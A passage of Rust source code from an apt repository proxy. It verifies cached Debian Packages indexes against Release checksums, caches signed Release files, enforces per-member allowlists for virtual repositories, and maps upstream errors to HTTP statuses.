/// it. Best-effort: `Ok(None)` when no cached Packages index covers the file
/// (which leaves the download's cache behaviour unchanged from before #2459).
/// `Err` only when the server is saturated with concurrent ingestion decodes
/// (#2561), which sheds the request with a retryable 503 before any upstream
/// fetch or cache write — the resolve fails cleanly, no partial state.
async fn resolve_pool_expected_checksum(
    db: &PgPool,
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
    component: &str,
    artifact_path: &str,
) -> crate::error::Result<Option<String>> {
    Ok(
        resolve_pool_index_entry(db, proxy, repo_id, repo_key, component, artifact_path)
            .await?
            .map(|(sha, _)| sha),
    )
}

/// The distribution a cached Packages index path belongs to:
/// `dists/{distribution}/{component}/binary-{arch}/Packages*` (a nested
/// distribution such as `bookworm/updates` included).
fn packages_index_distribution(cache_path: &str, component: &str) -> Option<String> {
    let rest = cache_path.strip_prefix("dists/")?;
    let at = rest.find(&format!("/{component}/binary-"))?;
    let distribution = &rest[..at];
    (!distribution.is_empty()).then(|| distribution.to_string())
}

/// A cached Packages index to look a pool file up in.
#[derive(Debug, Clone, PartialEq, Eq)]
struct IndexCandidate {
    /// Where it is cached.
    cache_path: String,
    /// The path it is decoded as (its compression suffix).
    name: String,
    /// The SHA-256 the suite's `Release` names it by (#5695). When set, the
    /// cached bytes are read only if they hash to it.
    sha256: Option<String>,
    /// The release that same `Release` names (#5695): read from the text the
    /// digest was checked against, never re-read after the check.
    release: Option<crate::services::scanner_service::OsRelease>,
}

/// What a cached Packages index records for a pool file.
struct PoolIndexEntry {
    /// The file's SHA-256.
    sha256: String,
    /// The index's distribution.
    distribution: String,
    /// The release of the `Release` the index was checked against.
    release: Option<crate::services::scanner_service::OsRelease>,
}

impl IndexCandidate {
    /// An index trusted as cached (the client-path Tier B resolver).
    fn unchecked(cache_path: String) -> Self {
        Self {
            name: cache_path.clone(),
            cache_path,
            sha256: None,
            release: None,
        }
    }
}

/// The cached Packages index, at `cache_path` and decoded as `name` says, that
/// lists `artifact_path`: its SHA-256 for the file and its distribution.
async fn pool_entry_in_indexes(
    proxy: &ProxyService,
    repo_key: &str,
    (component, artifact_path): (&str, &str),
    indexes: impl IntoIterator<Item = IndexCandidate>,
    ignore_expiry: bool,
) -> crate::error::Result<Option<PoolIndexEntry>> {
    for IndexCandidate {
        cache_path,
        name,
        sha256,
        release,
    } in indexes
    {
        // A `by-hash/` entry says what it must hash to, and so does an index
        // the suite's `Release` names (#5695): bytes that are not the ones
        // named decide nothing, however they got into the cache.
        let is_named = |digest: &str| {
            by_hash_sha256(&cache_path).is_none_or(|want| digest.eq_ignore_ascii_case(want))
                && sha256
                    .as_deref()
                    .is_none_or(|want| digest.eq_ignore_ascii_case(want))
        };
        // #7625: a table already parsed from these bytes needs neither the
        // body nor a hash of it.
        let held = match proxy
            .cached_digest(repo_key, &cache_path, ignore_expiry)
            .await
        {
            Some(digest) if is_named(&digest) => parsed_packages_cache().get(&digest, &name).await,
            _ => None,
        };
        let table = match held {
            Some(table) => table,
            None => {
                let cached = if ignore_expiry {
                    proxy
                        .get_cached_artifact_by_path_ignoring_expiry(repo_key, &cache_path)
                        .await
                } else {
                    // #6650: every pool download checks the same cached indexes, and
                    // with apt fetching indexes by hash they are mostly expired. Read
                    // through the metadata LRU, or each `.deb` waits on one sidecar
                    // read per index before its first byte.
                    proxy
                        .get_cached_artifact_by_path_memoised(repo_key, &cache_path)
                        .await
                };
                let Ok(Some(proxy_helpers::CachedBody { content: bytes, .. })) = cached else {
                    continue;
                };
                let digest =
                    crate::services::storage_service::StorageService::calculate_hash(&bytes);
                if !is_named(&digest) {
                    continue;
                }
                parsed_packages_index(&digest, &name, &bytes).await?
            }
        };
        let Some(table) = table else {
            continue;
        };
        if let Some(sha256) = resolve_pool_deb_checksum(&table, artifact_path) {
            let distribution =
                packages_index_distribution(&cache_path, component).unwrap_or_default();
            return Ok(Some(PoolIndexEntry {
                sha256,
                distribution,
                release,
            }));
        }
    }
    Ok(None)
}

/// [`resolve_pool_expected_checksum`] plus the distribution of the cached
/// Packages index that lists the file.
async fn resolve_pool_index_entry(
    db: &PgPool,
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
    component: &str,
    artifact_path: &str,
) -> crate::error::Result<Option<(String, String)>> {
    let Some(arch) = pool_file_arch(artifact_path) else {
        return Ok(None);
    };
    // `pool/updates/main/...` (Debian security) is listed by the `main` index,
    // not by an `updates` one; the route's component is `updates` there.
    let component = pool_file_index_component(artifact_path).unwrap_or(component);
    let indexes = cached_dists_paths(db, proxy, repo_id, repo_key)
        .await
        .into_iter()
        .filter(|path| is_matching_packages_index(path, component, &arch))
        .map(IndexCandidate::unchecked);
    Ok(
        pool_entry_in_indexes(proxy, repo_key, (component, artifact_path), indexes, false)
            .await?
            .map(|entry| (entry.sha256, entry.distribution)),
    )
}

/// The architecture a pool file's name names.
fn pool_file_arch(artifact_path: &str) -> Option<String> {
    let filename = artifact_path.rsplit('/').next()?;
    let (_, _, arch) = DebianHandler::parse_deb_filename(filename).ok()?;
    Some(arch)
}

/// The suite directories (`dists/bookworm`) with a cached release document.
fn cached_suite_dirs(cached_paths: &[String]) -> Vec<&str> {
    let mut dirs: Vec<&str> = cached_paths
        .iter()
        .filter_map(|path| {
            let (dir, leaf) = path.rsplit_once('/')?;
            (dir.starts_with("dists/") && matches!(leaf, "InRelease" | "Release")).then_some(dir)
        })
        .collect();
    dirs.sort_unstable();
    dirs.dedup();
    dirs
}

/// The component whose indexes list a pool file: `pool/{component}/...`, or
/// `pool/updates/{component}/...` in the Debian security archive, whose index
/// is still `dists/{suite}/{component}`.
fn pool_file_index_component(artifact_path: &str) -> Option<&str> {
    let mut segments = artifact_path.strip_prefix("pool/")?.split('/');
    match segments.next()? {
        "updates" => segments.next(),
        component => Some(component),
    }
}

/// Whether an index of `index_arch` can list a file of `file_arch`. An `_all`
/// package is listed in every architecture's index, the only ones apt fetches
/// (`No-Support-for-Architecture-all: Packages`).
fn index_arch_lists(index_arch: &str, file_arch: &str) -> bool {
    file_arch == "all" || index_arch == file_arch
}

/// A Packages index for a pool file that a suite's `Release` table names.
struct NamedPackagesIndex {
    /// The table's path, `main/binary-amd64/Packages.xz`.
    path: String,
    /// `main/binary-amd64`.
    dir: String,
    sha256: String,
}

impl NamedPackagesIndex {
    /// Where apt fetches it when the `Release` says `Acquire-By-Hash: yes`.
    fn by_hash_path(&self, suite_dir: &str) -> String {
        format!("{suite_dir}/{}/by-hash/SHA256/{}", self.dir, self.sha256)
    }
}

/// The Packages indexes a `Release` table names for `component` and `arch`, by
/// path. Only these are read under `by-hash/`, which keeps every earlier index,
/// immutable and cached for years: decoding all of them per pull would grow
/// without bound.
fn release_packages_indexes(
    release_text: &str,
    component: &str,
    arch: &str,
) -> Vec<NamedPackagesIndex> {
    let prefix = format!("{component}/binary-");
    let mut named: Vec<NamedPackagesIndex> =
        crate::formats::debian::parse_release_checksums(release_text)
            .into_iter()
            .filter_map(|(path, (sha256, _))| {
                let (index_arch, leaf) = path.strip_prefix(&prefix)?.split_once('/')?;
                let is_index = matches!(leaf, "Packages" | "Packages.gz" | "Packages.xz");
                (is_index && index_arch_lists(index_arch, arch)).then(|| NamedPackagesIndex {
                    dir: format!("{prefix}{index_arch}"),
                    path: path.clone(),
                    sha256,
                })
            })
            .collect();
    named.sort_unstable_by(|a, b| a.path.cmp(&b.path));
    named
}

/// Fetch the one index a pull needs of those a suite's `Release` names: the
/// first architecture's, smallest encoding first, by hash when the archive
/// serves it that way. `None` unless the bytes are the ones the `Release`
/// names. Cached like a client's fetch, so this happens once per index, but
/// only once verified (#5695): bytes the `Release` does not name are never
/// committed to the proxy cache, and a cached copy that no longer matches is
/// evicted and fetched again.
async fn fetch_named_packages_index(
    proxy: &ProxyService,
    repo: &crate::models::repository::Repository,
    suite_dir: &str,
    release_text: &str,
    named: &[NamedPackagesIndex],
) -> Option<IndexCandidate> {
    let dir = &named.first()?.dir;
    let index = [".xz", ".gz", ""].iter().find_map(|encoding| {
        let path = format!("{dir}/Packages{encoding}");
        named.iter().find(|n| n.path == path)
    })?;
    let by_hash = release_text
        .lines()
        .any(|line| line.trim().eq_ignore_ascii_case("Acquire-By-Hash: yes"));
    let cache_path = if by_hash {
        index.by_hash_path(suite_dir)
    } else {
        format!("{suite_dir}/{}", index.path)
    };
    let want = index.sha256.clone();
    let check: Box<crate::services::proxy_service::CachedBodyCheck> =
        Box::new(move |bytes: Bytes, _encoding: Option<String>| {
            let matches = crate::services::storage_service::StorageService::calculate_hash(&bytes)
                .eq_ignore_ascii_case(&want);
            Box::pin(async move { matches })
        });
    let body = proxy
        .fetch_artifact_with_cache_path_capped_checked(
            repo,
            &cache_path,
            &cache_path,
            proxy_helpers::LARGE_METADATA_MAX_BYTES,
            &*check,
        )
        .await
        .ok()?;
    // A fresh body that fails the check is returned uncached: still refuse it.
    let actual = crate::services::storage_service::StorageService::calculate_hash(&body.content);
    actual
        .eq_ignore_ascii_case(&index.sha256)
        .then(|| IndexCandidate {
            cache_path,
            name: index.path.clone(),
            sha256: Some(index.sha256.clone()),
            release: crate::api::handlers::proxy_scan_archive::os_release_from_apt_release(
                release_text,
            ),
        })
}

/// [`is_matching_packages_index`], with an `_all` file in any architecture's.
fn is_gated_packages_index(cache_path: &str, component: &str, arch: &str) -> bool {
    if arch != "all" {
        return is_matching_packages_index(cache_path, component, arch);
    }
    let leaf = cache_path.rsplit('/').next().unwrap_or("");
    cache_path.starts_with("dists/")
        && cache_path.contains(&format!("/{component}/binary-"))
        && matches!(leaf, "Packages" | "Packages.gz" | "Packages.xz")
}

/// The scan gate's [`resolve_pool_index_entry`] (#5170), which finds the suite
/// the way a real client's traffic leaves it findable: under `by-hash/`, where
/// apt fetches an index, for an `_all` file in any architecture's index, and
/// past the short cache TTL (a pool file is immutable, so an expired index that
/// lists it is still right about it). A client whose lists are current fetches
/// no index at all, so a suite whose `Release` is cached and whose index is not
/// has the index the `Release` names fetched, verified against that `Release`.
/// The file's SHA-256 and the release named by the very `Release` text its
/// index was checked against (#5695).
async fn resolve_gated_pool_index_entry(
    db: &PgPool,
    proxy: &ProxyService,
    (repo_id, repo_key, upstream_url): (uuid::Uuid, &str, &str),
    component: &str,
    artifact_path: &str,
) -> crate::error::Result<Option<(String, Option<crate::services::scanner_service::OsRelease>)>> {
    let Some(arch) = pool_file_arch(artifact_path) else {
        return Ok(None);
    };
    let component = pool_file_index_component(artifact_path).unwrap_or(component);
    let target = (component, artifact_path);
    let cached_paths = cached_dists_paths(db, proxy, repo_id, repo_key).await;
    let cached_set: std::collections::HashSet<&str> =
        cached_paths.iter().map(String::as_str).collect();
    let mut releases = HashMap::new();
    let mut indexes: Vec<IndexCandidate> = Vec::new();
    for path in cached_paths
        .iter()
        .filter(|path| is_gated_packages_index(path, component, &arch))
    {
        if let Some(index) =
            release_checked_index(proxy, repo_key, component, path, &mut releases).await
        {
            indexes.push(index);
        }
    }
    let mut without_an_index = Vec::new();
    for dir in cached_suite_dirs(&cached_paths) {
        let Some(text) = cached_apt_release_text(proxy, repo_key, dir).await else {
            continue;
        };
        let named = release_packages_indexes(&text, component, &arch);
        let suite_release =
            crate::api::handlers::proxy_scan_archive::os_release_from_apt_release(&text);
        let by_hash: Vec<IndexCandidate> = named
            .iter()
            .map(|index| IndexCandidate {
                cache_path: index.by_hash_path(dir),
                name: index.path.clone(),
                sha256: Some(index.sha256.clone()),
                release: suite_release.clone(),
            })
            .filter(|index| cached_set.contains(index.cache_path.as_str()))
            .collect();
        let suite_prefix = format!("{dir}/");
        // Worth a fetch only if listing the file would name a release: a
        // derivative's `Release` names none the scanner grades.
        if suite_release.is_some()
            && by_hash.is_empty()
            && !indexes
                .iter()
                .any(|index| index.cache_path.starts_with(&suite_prefix))
        {
            without_an_index.push((dir, text, named));
        }
        indexes.extend(by_hash);
    }
    if let Some(entry) = pool_entry_in_indexes(proxy, repo_key, target, indexes, true).await? {
        return Ok(Some((entry.sha256, entry.release)));
    }
    let repo = proxy_helpers::build_remote_repo_with_format(
        repo_id,
        repo_key,
        upstream_url,
        RepositoryFormat::Debian,
    );
    for (dir, text, named) in without_an_index {
        let Some(index) = fetch_named_packages_index(proxy, &repo, dir, &text, &named).await else {
            continue;
        };
        if let Some(entry) = pool_entry_in_indexes(proxy, repo_key, target, [index], true).await? {
            return Ok(Some((entry.sha256, entry.release)));
        }
    }
    Ok(None)
}

/// A suite `Release`'s SHA256 table (path -> (digest, size)) and the release
/// it names, both read from one cached `Release` text.
type CheckedRelease = (
    HashMap<String, (String, u64)>,
    Option<crate::services::scanner_service::OsRelease>,
);

/// A cached `Packages` index at `cache_path` as the gate may read it (#5695):
/// held to the digest its own suite's cached `Release` names it by, so bytes
/// cached before they were checked, or an index a later `Release` no longer
/// names, never decide a pull, and carrying the release that same `Release`
/// text names. `None` when that `Release` carries no SHA256 table (every
/// Debian and Ubuntu `Release` does), a table that does not name the index,
/// or one that names other bytes than those cached. A suite whose `Release`
/// is not cached has nothing to check the index against, and the index names
/// no release for the file.
async fn release_checked_index(
    proxy: &ProxyService,
    repo_key: &str,
    component: &str,
    cache_path: &str,
    releases: &mut HashMap<String, Option<CheckedRelease>>,
) -> Option<IndexCandidate> {
    let unchecked = IndexCandidate::unchecked(cache_path.to_string());
    let Some(distribution) = packages_index_distribution(cache_path, component) else {
        return Some(unchecked);
    };
    let dir = format!("dists/{distribution}");
    if !releases.contains_key(&dir) {
        let release = cached_apt_release_text(proxy, repo_key, &dir)
            .await
            .map(|text| {
                (
                    crate::formats::debian::parse_release_checksums(&text),
                    crate::api::handlers::proxy_scan_archive::os_release_from_apt_release(&text),
                )
            });
        releases.insert(dir.clone(), release);
    }
    let Some((table, release)) = releases.get(&dir).and_then(Option::as_ref) else {
        return Some(unchecked);
    };
    let release_relative = cache_path.strip_prefix(&format!("{dir}/"))?;
    // An empty table names nothing, so nothing here is vouched for.
    let (sha256, _) = table.get(release_relative)?;
    // Checked here as well as when it is read, so a suite whose only cached
    // index is not the one named counts as having none, and has the named
    // one fetched (which evicts the stale copy).
    // The body is read only when its sidecar does not already record the
    // digest named (#7625).
    let recorded = proxy.cached_digest(repo_key, cache_path, true).await;
    if !recorded.is_some_and(|digest| digest.eq_ignore_ascii_case(sha256)) {
        let cached = proxy
            .get_cached_artifact_by_path_ignoring_expiry(repo_key, cache_path)
            .await
            .ok()
            .flatten()?;
        if !crate::services::storage_service::StorageService::calculate_hash(&cached.content)
            .eq_ignore_ascii_case(sha256)
        {
            return None;
        }
    }
    Some(IndexCandidate {
        sha256: Some(sha256.clone()),
        release: release.clone(),
        ..unchecked
    })
}

// ---------------------------------------------------------------------------
// Signed-Release cache helpers (#1236)
//
// `apt update` polls InRelease and Release.gpg on every refresh; OpenPGP
// signing is multi-millisecond CPU work, so we cache the signed bytes keyed
// by SHA-256(unsigned Release || key fingerprint). The fingerprint is in the
// key so that a key rotation naturally invalidates the prior signature, and
// the content prefix means any Release flip rotates the key without needing
// an explicit invalidation pass — though we also evict from the revalidation
// path to keep the cache from growing unboundedly.
// ---------------------------------------------------------------------------

/// Variant tag included in cache keys so InRelease and Release.gpg cannot
/// collide even when they sign the same unsigned content with the same key.
#[derive(Clone, Copy)]
enum SignedReleaseVariant {
    InRelease,
    ReleaseGpg,
}

impl SignedReleaseVariant {
    fn as_str(self) -> &'static str {
        match self {
            SignedReleaseVariant::InRelease => "InRelease",
            SignedReleaseVariant::ReleaseGpg => "Release.gpg",
        }
    }
}

/// Compute the cache key for a signed Release artifact. The fingerprint
/// argument is the active signing key fingerprint (hex); when absent (no key
/// configured) the caller should be returning 404 anyway and never call this.
fn signed_release_cache_key(
    variant: SignedReleaseVariant,
    unsigned_release: &str,
    key_fingerprint: &str,
) -> String {
    let mut hasher = Sha256::new();
    hasher.update(variant.as_str().as_bytes());
    hasher.update(b"\0");
    hasher.update(key_fingerprint.as_bytes());
    hasher.update(b"\0");
    hasher.update(unsigned_release.as_bytes());
    hex::encode(hasher.finalize())
}

/// Look up a previously-signed Release artifact in the in-process cache.
///
/// An entry older than the signature-expiry-derived max age is treated as a
/// miss and dropped (#1327), so the caller re-signs and the client always
/// receives a signature comfortably inside its validity window. When signature
/// expiry is disabled (`SIGNATURE_EXPIRY_SECONDS=0`) there is no age bound and
/// only content-keyed invalidation applies, as before.
async fn signed_release_cache_get(state: &SharedState, cache_key: &str) -> Option<Bytes> {
    let max_age = signed_cache_max_age(state.config.signature_expiry_seconds);
    let now = chrono::Utc::now();

    {
        let cache = state.signed_release_cache.read().await;
        match cache.get(cache_key) {
            Some(entry) if signed_cache_entry_is_fresh(entry.inserted_at, now, max_age) => {
                return Some(entry.bytes.clone());
            }
            Some(_) => {} // stale: fall through to the eviction below
            None => return None,
        }
    }

    // Stale. Drop it so the entry cannot accumulate, then report a miss.
    let mut cache = state.signed_release_cache.write().await;
    if let Some(entry) = cache.get(cache_key) {
        if !signed_cache_entry_is_fresh(entry.inserted_at, now, max_age) {
            cache.remove(cache_key);
        }
    }
    None
}

/// Insert a freshly-signed Release artifact into the cache and update the
/// `(repo_key, distribution)` reverse index used for targeted invalidation.
/// A soft cap on total entries (`SIGNED_RELEASE_CACHE_MAX_ENTRIES`) bounds
/// worst-case memory; once exceeded the entire cache is dropped, which is
/// safe because every entry is reconstructible from its sign input.
async fn signed_release_cache_put(
    state: &SharedState,
    repo_key: &str,
    distribution: &str,
    cache_key: String,
    bytes: Bytes,
) {
    let mut cache = state.signed_release_cache.write().await;
    if cache.len() >= SIGNED_RELEASE_CACHE_MAX_ENTRIES {
        cache.clear();
        let mut idx = state.signed_release_cache_index.write().await;
        idx.clear();
    }
    cache.insert(
        cache_key.clone(),
        SignedReleaseCacheEntry {
            bytes,
            inserted_at: chrono::Utc::now(),
        },
    );
    drop(cache);

    let mut idx = state.signed_release_cache_index.write().await;
    let entry = idx
        .entry((repo_key.to_string(), distribution.to_string()))
        .or_default();
    if !entry.contains(&cache_key) {
        entry.push(cache_key);
    }
}

/// Evict all signed-Release entries belonging to the given
/// `(repo_key, distribution)`. Called from the revalidation path so
/// that an upstream Release flip drops the matching signed copies
/// when content changes.
async fn signed_release_cache_invalidate(state: &SharedState, repo_key: &str, distribution: &str) {
    let key = (repo_key.to_string(), distribution.to_string());
    let drained = {
        let mut idx = state.signed_release_cache_index.write().await;
        idx.remove(&key).unwrap_or_default()
    };
    if drained.is_empty() {
        return;
    }
    let mut cache = state.signed_release_cache.write().await;
    for cache_key in drained {
        cache.remove(&cache_key);
    }
}

/// Resolve the active signing key for a repository, returning a 404 when
/// none is configured. We refuse to silently fall through to unsigned
/// `InRelease` (#1236): clients trust the signature, so absence of a key
/// is a configuration error the operator needs to see, not a soft fallback.
///
/// The 404-vs-500 decision itself lives in `error_helpers::require_signing_key`
/// so RPM's repomd.xml.asc resolves its key identically (#2636).
async fn require_active_signing_key(
    signing_svc: &SigningService,
    repo_id: uuid::Uuid,
) -> Result<SigningKey, Response> {
    require_signing_key(signing_svc.get_active_key_for_repo(repo_id).await)
}

/// Resolve the keys that sign a repository's `Release` (#1329): the active key
/// (404 when none, as above) followed by any rotation predecessor still in its
/// overlap window, plus the signer-set fingerprint for the signed-Release cache
/// key. Outside an overlap window that is just the active key and its
/// fingerprint, so the cache keys are unchanged.
///
/// A key that can never produce OpenPGP (`key_type=rsa`, the default) is a 409
/// with a WARN (#5198), as on RPM. These routes are anonymous, so a 500 would
/// let any client drive ERROR logs and 500-rate alerts over an operator's config
/// mistake. `route` names the requested file in that WARN.
async fn release_signers(
    signing_svc: &SigningService,
    repo_id: uuid::Uuid,
    route: &'static str,
) -> Result<(Vec<SigningKey>, String), Response> {
    let key = require_active_signing_key(signing_svc, repo_id).await?;
    let key = require_openpgp_capable_key(key).inspect_err(|_resp| {
        tracing::warn!(
            repo_id = %repo_id,
            route,
            "Debian signed metadata requested but the repository's active signing key cannot \
             produce an OpenPGP signature (requires key_type='gpg')",
        );
    })?;
    let signers = signing_svc.openpgp_signers(key).await.map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            crate::api::handlers::internal_err_message("Failed to resolve signing keys", &e),
        )
            .into_response()
    })?;
    let fingerprint = signer_set_fingerprint(&signers);
    Ok((signers, fingerprint))
}

/// Apply a Virtual repo member's own P2 dist/component/architecture filter to
/// the requested `dists/` path, exactly as if the request had been served
/// directly from that Remote member (#2727).
///
/// The direct-fetch gate (`load_debian_filter` + `gate_debian_dists`) lives
/// behind `repo_remote_upstream`, which is `None` for a Virtual repo (a virtual
/// repo has no upstream of its own; the upstream lives on its MEMBERS). Before
/// this check the virtual paths enumerated their Remote members and fetched from
/// each WITHOUT consulting that member's allowlist, letting a client pull a
/// filtered-out distribution/component/architecture through the virtual repo.
///
/// Fail-closed for the member: an error loading the member's filter (DB error or
/// unparseable config, per #2672/#2725) OR an allowlist that excludes the
/// requested dist/component/arch (including the by-hash arch cross-check) marks
/// the member as DENY, so the caller skips it. Skipping affects only that
/// member: sibling members whose filter allows the path still aggregate
/// normally, and a member's filter-load error never fails the whole virtual
/// request open (skip-that-member is the safer default per #2727).
async fn virtual_member_dists_allowed(
    state: &SharedState,
    proxy: &ProxyService,
    member: &crate::models::repository::Repository,
    upstream_url: &str,
    distribution: &str,
    dists_suffix: &str,
) -> bool {
    let filter = match load_debian_filter(&state.db, member.id).await {
        Ok(f) => f,
        // Fail closed for THIS member (do not fall open to allow-all, and do not
        // 503 the whole virtual request over one member's config blip).
        Err(_) => return false,
    };
    if gate_debian_dists(&filter, upstream_url, distribution, dists_suffix).is_err() {
        return false;
    }
    // Cross-check the by-hash arch (arch encoded in the content hash, not the
    // path) against the member's signed Release, mirroring the direct catch-all.
    enforce_by_hash_arch(
        proxy,
        member.id,
        &member.key,
        upstream_url,
        &filter,
        distribution,
        dists_suffix,
    )
    .await
    .is_ok()
}

/// Iterate the virtual repo's Remote members for `upstream_path` and
/// return the first successful response. Checks the release epoch for
/// lazy invalidation before attempting the streaming fetch.
///
/// Error propagation:
///   * `404 / NotFound` — the member genuinely doesn't have this file;
///     continue to the next member.
///   * Non-404 (502 cap-exceeded, 503 upstream-down, etc.) — record the
///     first occurrence but **continue** to the next member so a
///     transient failure on a higher-priority mirror doesn't block a
///     healthy lower-priority one. If all members fail, the first
///     non-404 error is returned so the client sees the real cause. If
///     every member returned 404, `Ok(None)` lets the caller fall through
///     to the local-DB path (hosted repos).
async fn try_virtual_dists(
    state: &SharedState,
    auth: Option<&AuthExtension>,
    virtual_repo_id: uuid::Uuid,
    virtual_repo_key: &str,
    distribution: &str,
    upstream_path: &str,
    default_content_type: &'static str,
) -> Result<Option<Response>, Response> {
    let _ = virtual_repo_key;
    // Caller-authorized member walk (#3323). The per-member
    // `virtual_member_dists_allowed` gate below is the MEMBER's own dist/
    // component/arch allowlist, not a caller check — a private member's
    // Release, InRelease and Packages indexes were served to anyone who could
    // reach the public virtual parent.
    let members =
        proxy_helpers::authorized_virtual_members(&state.db, auth, virtual_repo_id).await?;
    let Some(proxy) = state.proxy_service.as_deref() else {
        return Ok(None);
    };
    // The path after `dists/{distribution}/`, used to gate each member's filter
    // (component/arch are derived from it). All callers build `upstream_path`
    // as `dists/{distribution}/{suffix}`; a path not of that shape has nothing
    // to serve here.
    let Some(dists_suffix) = upstream_path.strip_prefix(&format!("dists/{distribution}/")) else {
        return Ok(None);
    };
    let mut first_err: Option<Response> = None;
    for member in &members {
        let Some(upstream_url) = remote_member_upstream(member) else {
            continue;
        };

        // #2727: honor THIS member's own dist/component/arch allowlist before
        // serving its content through the virtual repo. A member whose filter
        // excludes the requested path (or whose filter cannot be loaded) is
        // skipped — treated as deny — so a filtered-out dist/component/arch
        // cannot be pulled via the virtual repo, while members that allow it
        // still aggregate.
        if !virtual_member_dists_allowed(
            state,
            proxy,
            member,
            upstream_url,
            distribution,
            dists_suffix,
        )
        .await
        {
            continue;
        }

        // Epoch-based lazy invalidation for this member's cache entry
        maybe_invalidate_by_epoch(proxy, &member.key, distribution, upstream_path).await;

        // Use a Debian-format repo so the cache TTL classifier sees the
        // real format: by-hash paths classify as Immutable (10-year TTL),
        // while ordinary dists/ index files stay Mutable (5-min TTL).
        let proxy_repo = proxy_helpers::build_remote_repo_with_format(
            member.id,
            &member.key,
            upstream_url,
            RepositoryFormat::Debian,
        );
        match proxy
            .fetch_artifact_capped(
                &proxy_repo,
                upstream_path,
                proxy_helpers::LARGE_METADATA_MAX_BYTES,
            )
            .await
        {
            Ok((content, upstream_ct)) => {
                return Ok(Some(build_dists_response(
                    content,
                    upstream_ct,
                    default_content_type,
                )));
            }
            Err(e) => {
                if matches!(e, crate::error::AppError::NotFound(_)) {
                    continue;
                }
                first_err.get_or_insert(map_proxy_err(e));
            }
        }
    }
    match first_err {
        Some(err) => Err(err),
        None => Ok(None),
    }
}

/// Check the release epoch and invalidate the cache entry if stale.
/// Dependent files are invalidated on demand when next requested,
/// not eagerly when Release changes.
async fn maybe_invalidate_by_epoch(
    proxy: &ProxyService,
    repo_key: &str,
    distribution: &str,
    path: &str,
) {
    // Immutable paths (by-hash, pool/) never need epoch invalidation —
    // their content is pinned, so a Release change cannot affect them.
    if cache_classifier::classify(&RepositoryFormat::Debian, path).is_immutable() {
        return;
    }

    let metadata_key = match ProxyService::cache_metadata_key(proxy.cache_scope(), repo_key, path) {
        Ok(k) => k,
        Err(_) => return,
    };
    let metadata = match proxy.load_cache_metadata_pub(&metadata_key).await {
        Some(m) => m,
        None => return,
    };

    if proxy
        .is_dists_epoch_expired(repo_key, distribution, metadata.cached_at)
        .await
    {
        let _ = proxy.invalidate_cache_by_key(repo_key, path).await;
    }
}

/// Change-detection variant of [`try_virtual_dists`]. Uses TTL +
/// conditional-request + epoch-based lazy invalidation for virtual repo
/// members' Release/InRelease files.
///
/// Error propagation mirrors [`try_virtual_dists`]:
///   * `NotFound` (404) — continue to the next member.
///   * Non-404 — record the first occurrence but continue; return it
///     only if no member succeeds. This preserves multi-mirror failover
///     while still surfacing real failures (502, 503, etc.) instead of
///     silently falling through to an empty local DB.
async fn try_virtual_dists_detecting_change(
    state: &SharedState,
    auth: Option<&AuthExtension>,
    virtual_repo_id: uuid::Uuid,
    virtual_repo_key: &str,
    distribution: &str,
    upstream_path: &str,
    default_content_type: &'static str,
) -> Result<Option<Response>, Response> {
    let _ = virtual_repo_key;
    // Caller-authorized member walk (#3323). The per-member
    // `virtual_member_dists_allowed` gate below is the MEMBER's own dist/
    // component/arch allowlist, not a caller check — a private member's
    // Release, InRelease and Packages indexes were served to anyone who could
    // reach the public virtual parent.
    let members =
        proxy_helpers::authorized_virtual_members(&state.db, auth, virtual_repo_id).await?;
    let Some(proxy) = state.proxy_service.as_deref() else {
        return Ok(None);
    };
    // The path after `dists/{distribution}/`, used to gate each member's filter.
    let Some(dists_suffix) = upstream_path.strip_prefix(&format!("dists/{distribution}/")) else {
        return Ok(None);
    };
    let mut first_err: Option<Response> = None;
    for member in &members {
        let Some(upstream_url) = remote_member_upstream(member) else {
            continue;
        };

        // #2727: honor THIS member's own dist/component/arch allowlist before
        // revalidating/serving its Release/InRelease content through the virtual
        // repo. A member that excludes the requested dist (or whose filter fails
        // to load) is skipped — treated as deny.
        if !virtual_member_dists_allowed(
            state,
            proxy,
            member,
            upstream_url,
            distribution,
            dists_suffix,
        )
        .await
        {
            continue;
        }

        let pseudo_repo = proxy_helpers::build_remote_repo(member.id, &member.key, upstream_url);
        match proxy
            .fetch_dists_with_revalidation(
                &pseudo_repo,
                upstream_path,
                distribution,
                DEFAULT_DISTS_INDEX_TTL_SECS,
            )
            .await
        {
            Ok((content, upstream_ct, changed)) => {
                if changed {
                    signed_release_cache_invalidate(state, &member.key, distribution).await;
                }
                return Ok(Some(build_dists_response(
                    content,
                    upstream_ct,
                    default_content_type,
                )));
            }
            Err(e) => {
                if matches!(e, crate::error::AppError::NotFound(_)) {
                    continue;
                }
                first_err.get_or_insert(map_proxy_err(e));
            }
        }
    }
    match first_err {
        Some(err) => Err(err),
        None => Ok(None),
    }
}

fn map_proxy_err(e: crate::error::AppError) -> Response {
    let (status, msg) = proxy_err_status_and_message(&e);
    (status, msg).into_response()
}

/// Pure helper that decides the HTTP status and message for an
/// `AppError` returned from `ProxyService::fetch_dists_with_revalidation`.
/// Factored out of [`map_proxy_err`] so the mapping table can be unit
/// tested without constructing an `axum::Response`.
fn proxy_err_status_and_message(e: &crate::error::AppError) -> (StatusCode, String) {
    match e {
        crate::error::AppError::NotFound(msg) => (StatusCode::NOT_FOUND, msg.clone()),
        // A Package Age Policy hold (409) or a download the scan policy blocks
        // (403) is a policy answer, not an upstream failure, so it keeps its
        // status as on the pool path (#7252)
        crate::error::AppError::Conflict(msg) => (StatusCode::CONFLICT, msg.clone()),
        crate::error::AppError::Authorization(msg) => (StatusCode::FORBIDDEN, msg.clone()),
        other => (
            StatusCode::BAD_GATEWAY,
            format!("Upstream fetch failed: {}", other),
        ),
    }
}

/// Generate the Release content locally (shared by Release, InRelease,
/// and Release.gpg handlers). Returns the text and the repo for signing.
async fn local_release_content(
    state: &SharedState,
    auth: Option<&AuthExtension>,
    repo_key: &str,
    distribution: &str,
) -> Result<(String, RepoInfo), Response> {
    let repo = resolve_debian_repo(&state.db, repo_key).await?;
    let sources = index_source_repos(state, auth, &repo).await?;
    let release = generate_release_content(state, repo.id, &sources, distribution).await?;
    Ok((release, repo))
}

/// The repositories a locally generated index is built from. A Virtual holds
/// no artifacts of its own, so its index is the union of the Local and Staging
/// members the caller may read, in priority order (#6548). A Virtual with none
/// answers 404 rather than signing an empty index
async fn index_source_repos(
    state: &SharedState,
    auth: Option<&AuthExtension>,
    repo: &RepoInfo,
